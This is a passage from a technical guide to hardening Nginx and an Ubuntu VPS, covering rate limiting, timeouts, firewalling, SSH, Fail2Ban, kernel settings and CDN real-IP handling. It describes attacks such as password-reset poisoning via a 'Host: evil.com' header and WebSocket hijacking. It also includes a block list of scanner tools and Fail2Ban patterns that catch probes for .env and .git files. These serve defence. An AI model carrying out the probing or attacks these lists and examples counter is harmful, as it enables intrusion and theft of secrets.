  proxy_set_header X-Original-URL    "";
  proxy_set_header X-Rewrite-URL     "";
  ```
  - **Gotcha:** Setting a header to `""` (empty string) tells Nginx to **completely remove** that header before sending the request upstream. Also note: if Nginx is directly facing the internet, use `X-Forwarded-For $remote_addr` instead of `$proxy_add_x_forwarded_for`, because `$proxy_add_x_forwarded_for` *appends* `$remote_addr` to whatever fake `X-Forwarded-For` header the attacker sent!

---

### 4.2 Preventing Host Header Injection (`444` Catch-All Default Server)
- **What it is:** A `default_server` block returning Nginx's non-standard `444` status code — Context: `http` (a `server` block).
- **How it works internally:** When a client connects to your VPS IP on port 80 or 443 and sends an unrecognized `Host` header (e.g., `Host: evil.com` or `Host: 203.0.113.10`), Nginx searches all `server_name` directives. If none match, Nginx routes the request to the `default_server` (or the first `server` block in the config if no `default_server` is specified). Returning `444` instructs Nginx to **immediately close the TCP socket with a RST/FIN without sending any HTTP response headers or body**.
- **Why it is needed (Real-world attack scenario):**
  - **Password Reset Poisoning:** Without a catch-all block, Nginx routes `Host: evil.com` to your application. If your backend generates password-reset links using the `Host` header (`https://${req.headers.host}/reset?token=...`), an attacker triggers a password reset for a victim, and the victim receives an email with a link to `https://evil.com/reset?token=SECRET`.
  - **Web Cache Poisoning & Direct-IP Scanning:** Bots scanning raw IPv4 ranges get silently dropped (`444`) instead of hitting your backend app.
- **Production config & gotchas:**
  ```nginx
  # Catch-all for unknown domains / direct IP access on HTTP (Port 80)
  server {
      listen 80 default_server;
      listen [::]:80 default_server;
      server_name _;
      return 444;
  }

  # Catch-all for unknown domains / direct IP access on HTTPS (Port 443)
  server {
      listen 443 ssl default_server;
      listen [::]:443 ssl default_server;
      server_name _;

      # Modern Nginx (1.19.4+) can reject the TLS handshake immediately without needing a cert:
      ssl_reject_handshake on;

      # (On Nginx < 1.19.4, provide a self-signed dummy cert and return 444 instead)
  }
  ```
  - **Gotcha:** `ssl_reject_handshake on;` (Nginx 1.19.4+) is even better than `return 444;` on port 443 because it aborts at the TLS SNI step—preventing scanners from even seeing your real domain's TLS certificate!

---

### 4.3 Securing WebSockets (`Upgrade`, `Connection`, Timeouts & Caps)
- **What it is:**
  - `map $http_upgrade $connection_upgrade { default upgrade; '' close; }` — Context: `http`
  - `proxy_set_header Upgrade $http_upgrade;` / `proxy_set_header Connection $connection_upgrade;` — Context: `location`
- **How it works internally:** WebSockets begin as an HTTP/1.1 `GET` request with `Upgrade: websocket` and `Connection: Upgrade`. Nginx must use `proxy_http_version 1.1` (because its default `1.0` does not support `Upgrade` or keepalive) and forward those hop-by-hop headers. Once the backend responds `101 Switching Protocols`, Nginx switches the connection into a **raw bidirectional TCP tunnel** between client and upstream.
- **Why it is needed (Real-world attack scenario):**
  - **File Descriptor / Connection Exhaustion:** Unlike short-lived HTTP requests, WebSocket connections stay open indefinitely. If you don't enforce `limit_conn` per IP and reasonable `proxy_read_timeout` / `proxy_send_timeout`, an attacker can open thousands of idle WebSocket connections and exhaust all upstream worker slots or OS file descriptors.
  - **Cross-Site WebSocket Hijacking (CSWSH):** If your WebSocket endpoint authenticates via cookies and doesn't validate the `Origin` header, a malicious site can open `new WebSocket('wss://example.com/ws')` using the victim's cookies.
- **Production config & gotchas:**
  ```nginx
  # In http { ... } context:
  map $http_upgrade $connection_upgrade {
      default upgrade;
      ''      close;
  }

  # In server { ... } context:
  location /ws/ {
      # Limit concurrent WebSocket connections per IP (defined in Part 5)
      limit_conn conn_per_ip 20;

      # Validate Origin to mitigate Cross-Site WebSocket Hijacking (CSWSH)
      # (Note: also validate Origin in your backend!)
      proxy_pass http://127.0.0.1:8080;
      proxy_http_version 1.1;
      proxy_set_header Upgrade $http_upgrade;
      proxy_set_header Connection $connection_upgrade;
      proxy_set_header Host $host;
      proxy_set_header X-Real-IP $remote_addr;
      proxy_set_header X-Forwarded-For $remote_addr;
      proxy_set_header X-Forwarded-Proto $scheme;

      # Timeouts: drop dead/half-open sockets if no ping/pong occurs within 60s
      proxy_read_timeout 60s;
      proxy_send_timeout 60s;
      proxy_connect_timeout 10s;
  }
  ```
  - **Gotcha:** Always configure application-level WebSocket `ping`/`pong` heartbeats faster than `proxy_read_timeout` (e.g., ping every 25s when `proxy_read_timeout` is `60s`), otherwise Nginx will disconnect idle but legitimate users after 60 seconds.

---

### 4.4 Hiding Internal, Admin & Metrics Endpoints
- **What it is:**
  - IP Allowlisting: `allow <CIDR>; deny all;` — Context: `http`, `server`, `location`
  - Basic Auth: `auth_basic "Restricted"; auth_basic_user_file /etc/nginx/.htpasswd;` — Context: `http`, `server`, `location`
  - Mutual TLS (mTLS): `ssl_client_certificate <ca.pem>; ssl_verify_client on;` — Context: `http`, `server`
- **How it works internally:**
  - `allow`/`deny`: Evaluated sequentially top-to-bottom against `$remote_addr` during Nginx's access phase. First match wins.
  - `auth_basic`: Checks the `Authorization: Basic ...` header against bcrypt/apr1 hashes in `.htpasswd` before forwarding to upstream.
  - **mTLS (`ssl_verify_client`):** During the TLS handshake, Nginx sends a `CertificateRequest` frame to the client. If the client does not present a valid X.509 certificate signed by your private CA (`ssl_client_certificate`), Nginx aborts the connection with `400`/`403` before any HTTP request is even parsed.
- **Why it is needed (Real-world attack scenario):** Endpoints like `/metrics` (Prometheus), `/admin`, `/actuator`, `/graphql` playgrounds, or `/health/detailed` leak internal memory stats, dependency versions, internal IPs, or admin panels. Leaving them publicly reachable invites reconnaissance and brute-force attacks.
- **Production config & gotchas:**
  ```nginx
  # Option 1: IP Allowlist (e.g., VPN / Office / Monitoring server only)
  location /metrics {
      allow 127.0.0.1;
      allow 10.8.0.0/24; # Internal VPN subnet
      deny all;
      proxy_pass http://127.0.0.1:8080;
  }

  # Option 2: HTTP Basic Auth (use with HTTPS only!)
  location /admin/ {
      auth_basic "Restricted Admin Area";
      auth_basic_user_file /etc/nginx/.htpasswd; # Created via: htpasswd -B -c /etc/nginx/.htpasswd admin
      proxy_pass http://127.0.0.1:8080;
  }
  ```
  - **Gotcha:** Store `.htpasswd` outside `/var/www/` (e.g., `/etc/nginx/.htpasswd`) with `chmod 640` owned by `root:www-data`, and generate passwords with bcrypt (`htpasswd -B`), never legacy MD5/crypt.

---

### 4.5 Request Buffering & `proxy_hide_header`
- **What it is:**
  - `proxy_request_buffering on;` / `proxy_buffering on;` — Context: `http`, `server`, `location`
  - `proxy_hide_header X-Powered-By;` — Context: `http`, `server`, `location`
- **How it works internally:**
  - **`proxy_request_buffering on;` (default):** Nginx reads the **entire** HTTP request body from the slow client into memory/temp disk *before* opening a connection to the upstream backend. Similarly, `proxy_buffering on;` reads the backend's response quickly so the backend worker is freed immediately while Nginx trickles bytes out to slow mobile clients.
  - **`proxy_hide_header`:** Strips specific response headers emitted by the backend (like `X-Powered-By: Express`, `X-AspNet-Version`, `Server: gunicorn`) before sending the response to the client.
- **Why it is needed (Real-world attack scenario):**
  - If `proxy_request_buffering off;` is enabled globally, a slow attacker sending a 10 MB POST body at 1 byte/sec ties up an expensive backend application worker (Python/Node/Java thread) for hours, causing an instant application-layer DoS. (Only disable `proxy_request_buffering` on dedicated streaming/large-upload routes if required.)
  - `X-Powered-By` reveals the exact backend framework, aiding targeted CVE attacks.
- **Production config:**
  ```nginx
  # Hide backend technology fingerprints
  proxy_hide_header X-Powered-By;
  proxy_hide_header X-AspNet-Version;
  proxy_hide_header Server;

  # Keep buffering ON globally to shield backend workers from slow clients
  proxy_request_buffering on;
  proxy_buffering on;
  ```

---

## Part 5: DDoS, Slowloris & Brute-Force Mitigation in Nginx

Layer-7 (HTTP) floods, credential-stuffing brute force, and slow-socket attacks target your application's CPU, database, and worker slots rather than your raw network bandwidth. Nginx can neutralize most of these in user space at minimal CPU/RAM cost.

### 5.1 Leaky-Bucket Rate Limiting (`limit_req_zone`, `limit_req`, `burst`, `nodelay`, `delay`)
- **What it is:**
  - `limit_req_zone <key> zone=<name>:<size> rate=<rate>;` — Context: `http`
  - `limit_req zone=<name> [burst=<n>] [nodelay | delay=<n>];` — Context: `http`, `server`, `location`
  - `limit_req_status 429;` — Context: `http`, `server`, `location`
- **How it works internally:**
  Nginx implements the **Leaky Bucket algorithm** backed by a shared memory slab (`zone=name:10m`, where `1m` holds ~16,000 IP state entries).
  - Imagine a bucket with a hole in the bottom that leaks at a constant `rate` (e.g., `10r/s` = 1 request every 100ms).
  - **`burst=20`:** Gives the bucket a queue capacity of 20 requests. If 15 requests arrive in the same millisecond (e.g., a browser loading CSS/JS/API calls simultaneously), they fit in the bucket instead of failing immediately.
  - **Without `nodelay`:** Queued requests are **artificially delayed** and dripped out 1 every 100ms (`10r/s`), which makes normal page loads feel laggy.
  - **With `nodelay`:** Burst requests up to `burst=20` are served **immediately** with zero latency, while their slots in the bucket still drain at `10r/s` (preventing sustained abuse). Anything exceeding `burst` is rejected immediately with `429 Too Many Requests` (when `limit_req_status 429;` is set; Nginx defaults to `503`, which confuses clients and monitoring).
  - **With `delay=10`:** A hybrid approach—the first 10 burst requests are served immediately (`nodelay`), and requests 11–20 are smoothed/throttled at `rate`.
- **Why it is needed (Real-world attack scenario):**
  - **Credential Stuffing / Brute Force:** An attacker runs a script sending 500 `POST /auth/login` requests per second to guess passwords or burn expensive `bcrypt`/`argon2` CPU cycles, starving the server for everyone else.
  - **Expensive API Scraping:** Bots hammer `/api/search` or `/uploads` repeatedly. Per-route zones let you keep `/auth/` ultra-strict (`5r/m`) while allowing `/api/` (`30r/s`) to remain responsive.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/conf.d/rate-limits.conf (http context)
  limit_req_status 429;
  limit_req_log_level warn;

  # Separate shared memory zones per traffic profile
  limit_req_zone $binary_remote_addr zone=req_auth:10m   rate=5r/m;   # 1 req every 12s (login/register/reset)
  limit_req_zone $binary_remote_addr zone=req_api:10m    rate=20r/s;  # General API
  limit_req_zone $binary_remote_addr zone=req_upload:10m rate=2r/s;   # Heavy file uploads

  # Inside server { ... } context:
  location /auth/ {
      limit_req zone=req_auth burst=5 nodelay;
      proxy_pass http://127.0.0.1:8080;
  }

  location /api/ {
      limit_req zone=req_api burst=40 delay=20;
      proxy_pass http://127.0.0.1:8080;
  }

  location /uploads/ {
      limit_req zone=req_upload burst=5 nodelay;
      proxy_pass http://127.0.0.1:8080;
  }
  ```
  - **Gotcha:** Always use `$binary_remote_addr` instead of `$remote_addr` as the key—IPv4 binary addresses take only 4 bytes (vs up to 15 bytes as ASCII string), fitting nearly 3x more IPs in the same 10 MB shared memory zone. Also, if you are behind a CDN/Cloudflare, you **must** configure `ngx_http_realip_module` (Part 7), otherwise `$binary_remote_addr` is the CDN's IP and you will rate-limit *all* your users at once!

---

### 5.2 Connection Limiting (`limit_conn_zone` & `limit_conn`)
- **What it is:**
  - `limit_conn_zone $binary_remote_addr zone=conn_per_ip:10m;` — Context: `http`
  - `limit_conn conn_per_ip 20;` — Context: `http`, `server`, `location`
  - `limit_conn_status 429;` — Context: `http`, `server`, `location`
- **How it works internally:** Tracks the number of **concurrently active** requests/connections per key (`$binary_remote_addr`) in shared memory. A connection is only counted while Nginx is actively processing a request (reading headers/body or proxying/sending a response)—idle keepalive connections are not counted, *except* upgraded WebSocket tunnels which remain active until closed.
- **Why it is needed (Real-world attack scenario):** An attacker opens 5,000 simultaneous connections to download a 50 MB file or hold open 5,000 WebSocket connections, exhausting `worker_connections` or upstream database pools.
- **Production config & gotchas:**
  ```nginx
  # http context
  limit_conn_status 429;
  limit_conn_zone $binary_remote_addr zone=conn_per_ip:10m;

  # server or location context
  limit_conn conn_per_ip 25;
  ```
  - **Gotcha:** Modern browsers open up to 6 parallel HTTP/1.1 connections (or 1 multiplexed HTTP/2 connection) per origin. Setting `limit_conn` too low (e.g., `2`) will break normal page loads on HTTP/1.1 clients or NATted corporate/mobile networks. `20–30` per IP is a safe starting point.

---

### 5.3 Bandwidth Throttling (`limit_rate` & `limit_rate_after`)
- **What it is:**
  - `limit_rate 500k;` — Context: `http`, `server`, `location`, `if in location`
  - `limit_rate_after 2m;` — Context: `http`, `server`, `location`, `if in location`
- **How it works internally:** Caps the data transmission speed **per individual connection** (in bytes/sec). Combined with `limit_rate_after 2m;`, Nginx sends the first 2 MB at full network speed (so normal web assets and small files load instantaneously), and then throttles the remainder of that response to 500 KB/s.
- **Why it is needed (Real-world attack scenario):** A botnet repeatedly downloads large static assets, videos, or exported archives to saturate your VPS's outbound network interface or rack up massive bandwidth overage bills.
- **Production config:**
  ```nginx
  location /downloads/ {
      limit_conn conn_per_ip 3;
      limit_rate_after 2m;
      limit_rate 512k;
  }
  ```

---

### 5.4 Slowloris & Slow-Read Protection (Timeouts & Socket Reset)
- **What it is:**
  - `client_header_timeout 10s;` — Context: `http`, `server`
  - `client_body_timeout 10s;` — Context: `http`, `server`, `location`
  - `send_timeout 10s;` — Context: `http`, `server`, `location`
  - `keepalive_timeout 15s;` — Context: `http`, `server`, `location`
  - `reset_timedout_connection on;` — Context: `http`, `server`, `location`
- **How it works internally:**
  - `client_header_timeout`: Maximum time allowed between successive read operations while receiving client HTTP request headers (default is a generous `60s`).
  - `client_body_timeout`: Maximum time allowed between successive read operations while receiving the request body (default `60s`).
  - `send_timeout`: Maximum time between two successive write operations to the client (if the client stops reading/ACKing packets for 10s, Nginx drops it).
  - `keepalive_timeout`: How long an idle keepalive TCP connection stays open waiting for the next request (default `75s`).
  - `reset_timedout_connection on;`: When a connection times out, instead of doing a graceful 4-way TCP `FIN` handshake (which leaves the socket in `FIN_WAIT1` in kernel memory waiting for a dead attacker to ACK), Nginx sends an immediate **`TCP RST`**, freeing kernel socket buffers instantly.
- **Why it is needed (Real-world attack scenario):** **Slowloris / Slow POST / Slow Read.** An attacker opens 2,000 connections and sends `X-Garbage: a\r\n` every 55 seconds (just under Nginx's default 60s timeout), never finishing the HTTP request. With `10s` timeouts and `reset_timedout_connection on;`, Nginx purges those dead sockets every 10 seconds with zero lingering `FIN_WAIT` memory bloat.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/conf.d/hardening.conf (http context)
  client_header_timeout 10s;
  client_body_timeout   10s;
  send_timeout          10s;
  keepalive_timeout     15s;
  reset_timedout_connection on;
  ```
  - **Gotcha:** Note that `client_body_timeout` is the timeout **between two successive read operations**, NOT the total time to upload a large file. A legitimate user uploading a 50 MB file over a steady connection won't hit a `10s` `client_body_timeout` unless their network stalls completely for 10+ seconds.

---

### 5.5 Request & Buffer Size Caps
- **What it is:**
  - `client_max_body_size 1m;` — Context: `http`, `server`, `location`
  - `client_body_buffer_size 16k;` — Context: `http`, `server`, `location`
  - `client_header_buffer_size 1k;` — Context: `http`, `server`
  - `large_client_header_buffers 2 4k;` — Context: `http`, `server`
- **How it works internally:**
  - `client_max_body_size`: Checks `Content-Length` (and actual streamed bytes). Anything larger is rejected immediately with `413 Payload Too Large` before touching the upstream.
  - `client_body_buffer_size`: Allocates RAM per request for reading the body; if exceeded, Nginx spills the body to a temporary file on disk (which adds disk I/O). Keeping it small (`16k`–`32k`) prevents attackers from exhausting RAM with thousands of concurrent 1 MB POST bodies.
  - `client_header_buffer_size` & `large_client_header_buffers`: Caps the maximum size of the request line (URL) and HTTP headers. Anything larger returns `414 Request-URI Too Large` or `400 Request Header Or Cookie Too Large`.
- **Why it is needed (Real-world attack scenario):** An attacker sends 10,000 requests with 64 KB cookies or a 500 MB JSON body to exhaust server RAM (OOM kill) or fill up `/tmp`/`/var/lib/nginx` disk space.
- **Production config & gotchas:**
  ```nginx
  # Global tight defaults (http context)
  client_max_body_size        1m;
  client_body_buffer_size     16k;
  client_header_buffer_size   1k;
  large_client_header_buffers 2 4k;

  # Override ONLY on dedicated file-upload routes
  location /api/uploads/ {
      client_max_body_size 25m;
      proxy_pass http://127.0.0.1:8080;
  }
  ```

---

### 5.6 Blocking Bad Bots, Scanners & Empty User-Agents Cleanly with `map`
- **What it is:** `map $http_user_agent $bad_bot { ... }` — Context: `http` (evaluated lazily), paired with a single `if ($bad_bot) { return 444; }` in `server`.
- **How it works internally:** `map` is evaluated **only when the variable (`$bad_bot`) is referenced**, and it runs in the `http` context using compiled regexes without creating nested `location` contexts. Using a single `if ($bad_bot) { return 444; }` at the `server` level (outside `location`) avoids all `if`-is-evil pitfalls while dropping scanner connections immediately.
- **Why it is needed (Real-world attack scenario):** Vulnerability scanners (`nikto`, `sqlmap`, `wpscan`, `nuclei`, `zgrab`, `masscan`, `python-requests`) and headless scrapers send thousands of probing requests per minute. Dropping them at the edge saves CPU, upstream workers, and log disk space.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/conf.d/bad-bots.conf (http context)
  map $http_user_agent $bad_bot {
      default 0;
      ""      1; # Empty User-Agent
      ~*(nikto|sqlmap|wpscan|acunetix|nessus|openvas|nuclei|zgrab|masscan|nmap|dirbuster|gobuster|ffuf|havij) 1;
  }

  # Inside server { ... } context:
  if ($bad_bot) {
      return 444;
  }
  ```
  - **Gotcha:** Do **not** block `curl` or `python-requests` globally if your own health checks, webhook partners, or CLI users legitimately call your API with those User-Agents. Tailor the `map` to known attack tools and empty User-Agents (unless your mobile/IoT clients omit `User-Agent`).

---

## Part 6: Ubuntu/Linux VPS Security (Full-Stack Infrastructure)

Securing Nginx alone is pointless if attackers can bypass Nginx to hit your backend port directly, brute-force SSH, or crash the kernel with a SYN flood.

### 6.1 Firewalling with UFW / `iptables` (Zero Direct Backend Exposure)
- **What it is:** `ufw` (Uncomplicated Firewall) frontend to Linux `netfilter`/`iptables`/`nftables` — OS-level packet filter.
- **How it works internally:** Hooks into the Linux kernel's `INPUT` chain. Every incoming IP packet is inspected before reaching any user-space socket. `ufw default deny incoming` drops all packets on all ports except explicitly allowed ones (`22`, `80`, `443`).
- **Why it is needed (Real-world attack scenario):** Suppose your backend app listens on `0.0.0.0:8080` (very common default in Docker, Node, Python, and Go!). Even though Nginx proxies `443 -> 127.0.0.1:8080`, without a firewall an attacker scans `http://YOUR_VPS_IP:8080` and **completely bypasses** Nginx's TLS, rate limiting, security headers, and IP allowlists!
- **Production config & gotchas:**
  ```bash
  # 1. Bind your backend app ONLY to 127.0.0.1:8080 (not 0.0.0.0:8080)
  # 2. Configure UFW:
  sudo ufw default deny incoming
  sudo ufw default allow outgoing
  sudo ufw allow OpenSSH          # Or your custom SSH port (e.g., 2222/tcp)
  sudo ufw allow 80/tcp
  sudo ufw allow 443/tcp
  sudo ufw enable
  sudo ufw status verbose
  ```
  - **Gotcha (Docker + UFW trap!):** If you run Docker on the VPS, Docker **bypasses UFW** by inserting `DOCKER-USER` rules directly into `iptables`! Always bind Docker container ports to loopback (`127.0.0.1:8080:8080` in `docker-compose.yml`) rather than `8080:8080`, or attackers can still reach `VPS_IP:8080` even with UFW enabled.

---

### 6.2 SSH Hardening (`/etc/ssh/sshd_config`)
- **What it is:** OpenSSH daemon configuration in `/etc/ssh/sshd_config` (or `/etc/ssh/sshd_config.d/99-hardening.conf`).
- **How it works internally:** `sshd` enforces authentication methods, user allowlists, and retry limits during the SSHv2 transport/auth negotiation before spawning a login shell.
- **Why it is needed (Real-world attack scenario):** Every public VPS receives thousands of automated SSH password-guessing attacks against `root` daily. Disabling password auth and `root` login eliminates brute-force risk entirely.
- **Production config & gotchas:**
  ```bash
  # Generate an Ed25519 key on your local machine (faster & stronger than RSA-2048):
  ssh-keygen -t ed25519 -C "ops@example.com"
  ssh-copy-id -i ~/.ssh/id_ed25519.pub deploy@YOUR_VPS_IP
  ```
  ```ini
  # /etc/ssh/sshd_config.d/99-hardening.conf
  PermitRootLogin no
  PasswordAuthentication no
  KbdInteractiveAuthentication no
  PubkeyAuthentication yes
  AuthenticationMethods publickey
  AllowUsers deploy
  MaxAuthTries 3
  LoginGraceTime 20
  X11Forwarding no
  AllowAgentForwarding no
  ```
  ```bash
  # Test syntax BEFORE reloading, and keep your current SSH session open while testing a new login!
  sudo sshd -t && sudo systemctl reload ssh
  ```
  - **Gotcha:** Always test logging in from a *second* terminal window before closing your current SSH session—a typo in `AllowUsers` or missing `~/.ssh/authorized_keys` will lock you out of the VPS.

---

### 6.3 Fail2Ban (Custom Nginx Jails for `429`, `401/403`, and `404` Scanners)
- **What it is:** `fail2ban` daemon (`/etc/fail2ban/jail.local` and `/etc/fail2ban/filter.d/*.conf`).
- **How it works internally:** Fail2Ban tails log files (`/var/log/nginx/access.log`, `/var/log/auth.log`), matches lines against Python regex filters (`failregex`), tracks offending IPs in an SQLite state DB, and when `maxretry` is exceeded within `findtime`, executes an `iptables`/`nftables`/`ufw` ban action for `bantime` seconds—dropping the attacker's packets at the **kernel firewall** before they ever reach Nginx again.
- **Why it is needed (Real-world attack scenario):** Even when Nginx returns `429` or `404`, a botnet sending 500 requests/sec still forces Nginx workers to parse TLS handshakes and HTTP headers. Fail2Ban escalates repeat offenders to a kernel-level `DROP`, freeing Nginx completely.
- **Production config & gotchas:**
  ```ini
  # /etc/fail2ban/jail.local
  [DEFAULT]
  bantime  = 1h
  findtime = 10m
  maxretry = 5
  banaction = ufw

  [sshd]
  enabled = true
  maxretry = 3

  # Ban IPs repeatedly hitting Nginx rate limits (HTTP 429)
  [nginx-rate-limit]
  enabled  = true
  port     = http,https
  filter   = nginx-rate-limit
  logpath  = /var/log/nginx/access.log
  maxretry = 15
  findtime = 1m
  bantime  = 1h

  # Ban IPs brute-forcing auth (401/403)
  [nginx-auth-abuse]
  enabled  = true
  port     = http,https
  filter   = nginx-auth-abuse
  logpath  = /var/log/nginx/access.log
  maxretry = 10
  findtime = 5m
  bantime  = 2h

  # Ban vulnerability scanners triggering bursts of 404s
  [nginx-404-scan]
  enabled  = true
  port     = http,https
  filter   = nginx-404-scan
  logpath  = /var/log/nginx/access.log
  maxretry = 25
  findtime = 2m
  bantime  = 6h
  ```
  Create the matching filters:
  ```ini
  # /etc/fail2ban/filter.d/nginx-rate-limit.conf
  [Definition]
  failregex = ^<HOST> - .* "(GET|POST|PUT|DELETE|HEAD|PATCH) .*" 429 
  ignoreregex =

  # /etc/fail2ban/filter.d/nginx-auth-abuse.conf
  [Definition]
  failregex = ^<HOST> - .* "(GET|POST) .*" (401|403) 
  ignoreregex =

  # /etc/fail2ban/filter.d/nginx-404-scan.conf
  [Definition]
  failregex = ^<HOST> - .* "(GET|POST|HEAD) .*\.(php|asp|aspx|jsp|env|git|sql|bak).*" 404 
  ignoreregex =
  ```
  - **Gotcha:** Notice we matched specific scanner extensions (`.php`, `.env`, `.git`, `.sql`) in `nginx-404-scan` rather than *all* 404s, so a legitimate user whose browser requests missing favicons or broken image links doesn't get banned. Also, **never** enable Fail2Ban on Nginx logs if your server sits behind Cloudflare *without* `ngx_http_realip_module` configured—otherwise Fail2Ban will ban Cloudflare's edge IPs!

---

### 6.4 Linux Kernel TCP/IP Hardening (`/etc/sysctl.d/99-security.conf`)
- **What it is:** Kernel runtime parameters managed via `sysctl` in `/etc/sysctl.d/99-security.conf`.
- **How it works internally:** Modifies the Linux kernel's TCP/IP network stack directly in kernel space (zero user-space overhead):
  - `net.ipv4.tcp_syncookies = 1`: When the kernel's SYN queue fills up during a SYN flood, instead of dropping legitimate connections or allocating memory for half-open sockets, the kernel encodes connection state into the TCP `ISN` (Initial Sequence Number) cookie and only allocates socket memory if the client completes the 3-way handshake with a valid `ACK`.
  - `net.ipv4.tcp_max_syn_backlog = 4096`: Increases the half-open SYN queue size (default is often 128–1024).
  - `net.core.somaxconn = 4096`: Increases the maximum number of completed connections waiting for Nginx's `accept()` syscall.
  - `net.ipv4.conf.all.rp_filter = 1` (Reverse Path Filtering): Drops incoming packets whose source IP could not be routed back out the same network interface—stopping IP spoofing.
  - `net.ipv4.conf.all.accept_redirects = 0` & `send_redirects = 0`: Ignores ICMP redirect packets that could poison the VPS's routing table for Man-in-the-Middle attacks.
- **Production config & gotchas:**
  ```ini
  # /etc/sysctl.d/99-security.conf
  net.ipv4.tcp_syncookies = 1
  net.ipv4.tcp_max_syn_backlog = 4096
  net.core.somaxconn = 4096

  # Anti-spoofing (Reverse Path Filtering)
  net.ipv4.conf.all.rp_filter = 1
  net.ipv4.conf.default.rp_filter = 1

  # Disable ICMP redirects (prevent MITM route poisoning)
  net.ipv4.conf.all.accept_redirects = 0
  net.ipv4.conf.default.accept_redirects = 0
  net.ipv6.conf.all.accept_redirects = 0
  net.ipv4.conf.all.send_redirects = 0

  # Ignore ICMP broadcast pings (Smurf attack mitigation)
  net.ipv4.icmp_echo_ignore_broadcasts = 1
  ```
  ```bash
  sudo sysctl --system
  ```
  - **Gotcha:** `somaxconn` in `sysctl` should match or exceed Nginx's `listen 443 ssl backlog=4096;` if you tune `backlog`.

---

### 6.5 Memory / OOM Protection (Swap, `systemd` Limits & Low-RAM Tuning)
- **What it is:** Swapfile configuration, `systemd` service drop-ins, and Nginx worker sizing.
- **How it works internally:** On a 1 GB–2 GB RAM VPS with no swap, a brief traffic spike or memory leak triggers the Linux **OOM Killer**, which abruptly `SIGKILL`s your database or backend process. Adding a 1–2 GB swapfile gives the kernel breathing room, while `systemd` `MemoryMax` / `Restart=always` prevents any single service from starving the OS.
- **Production config:**
  ```bash
  # Create a 2GB swapfile on Ubuntu
  sudo fallocate -l 2G /swapfile
  sudo chmod 600 /swapfile
  sudo mkswap /swapfile
  sudo swapon /swapfile
  echo '/swapfile none swap sw 0 0' | sudo tee -a /etc/fstab

  # Keep swappiness low so RAM is preferred unless truly needed
  echo 'vm.swappiness = 10' | sudo tee /etc/sysctl.d/99-swap.conf
  sudo sysctl -p /etc/sysctl.d/99-swap.conf
  ```
  ```ini
  # /etc/systemd/system/nginx.service.d/limits.conf
  [Service]
  LimitNOFILE=65535
  Restart=on-failure
  RestartSec=5s
  ```

---

### 6.6 Automatic Security Updates, File Permissions & Log Rotation
- **Unattended Upgrades:**
  ```bash
  sudo apt update && sudo apt install -y unattended-upgrades
  sudo dpkg-reconfigure -plow unattended-upgrades
  ```
  Automatically installs Ubuntu security patches (OpenSSL, kernel, Nginx, OpenSSH) without manual intervention.
- **Least-Privilege File Permissions:**
  - Web files in `/var/www/app` should be owned by `deploy:www-data` (NOT `www-data:www-data`), with directories `750` (`drwxr-x---`) and files `640` (`-rw-r-----`). That way Nginx (`www-data`) can *read* static files, but if Nginx is ever compromised, it cannot *overwrite* your web root.
  - Private TLS keys (`/etc/ssl/private/` or `/etc/letsencrypt/live/`) must remain `root:root` (`600` / `700`), because Nginx's master process reads certificates as `root` before dropping privileges to `www-data`.
- **Log Rotation (`/etc/logrotate.d/nginx`):**
  Ensure `daily` rotation, `rotate 14`, `compress`, and `postrotate` sending `USR1` to `/var/run/nginx.pid` (which tells Nginx to reopen log file descriptors gracefully without dropping connections), preventing flood attacks from filling 100% of your root disk.

---

## Part 7: CDN / WAF Integration & Real-IP Restoration

Putting a reverse-proxy CDN/WAF (such as Cloudflare, Fastly, or AWS CloudFront) in front of your VPS absorbs volumetric Layer-3/4/7 DDoS attacks before packets ever reach your server—**but it introduces two critical security risks** if Nginx isn't reconfigured properly.

### 7.1 Restoring Real Visitor IPs (`ngx_http_realip_module`)
- **What it is:**
  - `set_real_ip_from <CIDR>;` — Context: `http`, `server`, `location`
  - `real_ip_header <Header-Name>;` — Context: `http`, `server`, `location`
  - `real_ip_recursive on;` — Context: `http`, `server`, `location`
- **How it works internally:**
  When a CDN proxies traffic to your origin, the TCP connection to Nginx comes from the **CDN's IP**, so `$remote_addr` and `$binary_remote_addr` become the CDN's IP. `ngx_http_realip_module` intercepts the request early (before rate-limiting, geo-blocking, `allow`/`deny`, and logging):
  1. It checks whether the TCP peer IP (`$remote_addr`) is in the `set_real_ip_from` trusted CIDR list.
  2. **Only if it matches**, Nginx replaces `$remote_addr` and `$binary_remote_addr` with the IP found in `real_ip_header` (e.g., `CF-Connecting-IP` or the rightmost non-trusted IP in `X-Forwarded-For` when `real_ip_recursive on;`).
- **Why it is needed (Real-world attack scenario):**
  - **Without `ngx_http_realip_module`:** Every user shares the same CDN IP in Nginx's `limit_req_zone`. Ten users on your site trigger `429` for *everyone*, and Fail2Ban bans the CDN itself!
  - **Trusting headers WITHOUT `set_real_ip_from` (Catastrophic mistake):** If your backend or Nginx blindly trusts `CF-Connecting-IP` or `X-Forwarded-For` from *any* IP (e.g., `set_real_ip_from 0.0.0.0/0;`), an attacker connecting directly to your origin IP sends `CF-Connecting-IP: 127.0.0.1` and **spoofs any IP**, bypassing rate limits, IP allowlists, and audit logs.
- **Production config & gotchas:**
  ```nginx
  # /etc/nginx/conf.d/cloudflare-realip.conf (http context)
  # Trusted Cloudflare IPv4 & IPv6 ranges (keep updated via cron from cloudflare.com/ips)
  set_real_ip_from 173.245.48.0/20;
  set_real_ip_from 103.21.244.0/22;
  set_real_ip_from 103.22.200.0/22;
  set_real_ip_from 103.31.4.0/22;
  set_real_ip_from 141.101.64.0/18;
  set_real_ip_from 108.162.192.0/18;
  set_real_ip_from 190.93.240.0/20;
  set_real_ip_from 188.114.96.0/20;
  set_real_ip_from 197.234.240.0/22;
  set_real_ip_from 198.41.128.0/17;
  set_real_ip_from 162.158.0.0/15;
  set_real_ip_from 104.16.0.0/13;
  set_real_ip_from 104.24.0.0/14;
  set_real_ip_from 172.64.0.0/13;
  set_real_ip_from 131.0.72.0/22;
  set_real_ip_from 2400:cb00::/32;
  set_real_ip_from 2606:4700::/32;
  set_real_ip_from 2803:f800::/32;
  set_real_ip_from 2405:b500::/32;
  set_real_ip_from 2405:8100::/32;
  set_real_ip_from 2a06:98c0::/29;
  set_real_ip_from 2c0f:f248::/32;

  real_ip_header CF-Connecting-IP;
  ```
